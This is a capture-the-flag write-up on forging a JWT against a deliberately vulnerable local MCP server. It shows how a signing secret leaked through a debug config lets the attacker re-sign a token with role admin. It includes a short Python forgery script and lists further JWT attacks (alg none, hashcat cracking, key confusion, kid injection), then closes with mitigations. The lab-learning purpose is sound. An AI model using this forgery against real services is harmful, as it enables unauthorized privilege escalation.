# Challenge 11 — JWT Claim Forgery

**Date:** December 27, 2026  
**Tier:** identity  
**Endpoint:** http://localhost:9011/mcp  
**Attack class:** identity forgery / privilege escalation via leaked HMAC signing secret

## Blind guess

`config://jwt` and `get_server_config` both advertise JWT settings, with a "do not expose signing_secret" note — hinting the secret is, in fact, exposed. HS256 is symmetric: anyone with the secret can sign arbitrary claims. Hypothesis: leak secret → forge `role: admin` → access_admin.

## Attack

**Method A — GUI tooling (performed):**

1. `get_server_config()` → leaks `jwt_secret: s3cret_key_2024` (debug_mode: true).
2. `login("guest","guest")` → legitimate JWT, `role: user`.
3. `verify_token` + `whoami` → confirmed claims (`sub=guest`, `role=user`, `iss`, `iat`, `exp`).
4. `access_admin(user_token)` → **ACCESS DENIED** (baseline proving authorization is enforced).
5. Decoded JWT in CyberChef → edited payload `role: "user"` → `"admin"` (kept original `iat`/`exp` — still within the 3600s lifetime).
6. Re-signed with the leaked secret. CyberChef signing bugged out; fell back to **jwt.io** (screenshot captured): HS256, secret `s3cret_key_2024` → forged token.
7. `verify_token(forged)` → "Signature valid: yes", `role=admin`.
8. `access_admin(forged)` → admin dashboard + flag.

<img width="480" alt="jwt.io HS256 forged token" src="https://github.com/user-attachments/assets/49c7b073-2f5d-4913-ad15-23a527aa8e19" />

**Method B — programmatic forgery (reproducible):**

```python
import hmac, hashlib, base64, json, time

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header  = b64url(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
payload = b64url(json.dumps({
    "sub":"guest","role":"admin","iss":"dvmcp-challenge11",
    "iat":int(time.time()),"exp":int(time.time())+3600
}).encode())
sig = hmac.new(b"s3cret_key_2024", f"{header}.{payload}".encode(), hashlib.sha256).digest()
forged = f"{header}.{payload}.{b64url(sig)}"
```

## Evidence

Secret leak:

```text
jwt_secret: s3cret_key_2024
debug_mode: true
```

Baseline denial:

```text
User 'guest' has role 'user'. Admin role is required.
```

Forged verification:

```text
sub: guest
role: admin
Signature valid: yes
```

Admin access:

```text
Authenticated as: guest (role=admin) … Flag: DVMCP{ch11_1d3nt1ty_1nj3ct_7x9k}
```

> Note the incoherent identity `guest` + `admin` accepted without question — authorization trusts the role claim alone.

## Why it works

**The trust failure:** symmetric signing means possession of the secret equals the ability to mint any identity. The secret leaked via a debug/config surface, and the server validates only the signature + role claim — never against an authoritative identity store. The forged signature is cryptographically valid; nothing distinguishes it from an issued token.

**Component failed:** secrets management (secret in debug output/resource), claim validation (no identity-store check), debug endpoint exposure.

## Mitigation

- **Never expose signing secrets** via config/debug endpoints or resources; disable these in production.
- **High-entropy secrets** (256+ bits); rotate on exposure.
- **Validate claims against an authoritative identity store** — reject incoherent identities (guest with admin role).
- **Prefer asymmetric signing** (RS256/ES256): verifiers hold only the public key (and pin the expected `alg` to prevent confusion attacks).
- **Short lifetimes;** monitor for role-claim anomalies.

## Reuse value

**Generalizes?** Yes — HS256 APIs with leaked/weak secrets are a common real-world priv-esc. This is the same trust primitive as Kerberos ticket forgery: control the signing key → mint identity.

**How to detect/test:** grep config/debug/resources for secrets; decode any JWT and inspect claims. When the secret is NOT leaked, test the rest of the JWT family: `alg: none`, weak-secret cracking (`hashcat -m 16500`), RS256→HS256 key-confusion, `kid` injection. **Defense:** alert on impossible claim combinations and role changes for a stable `sub`.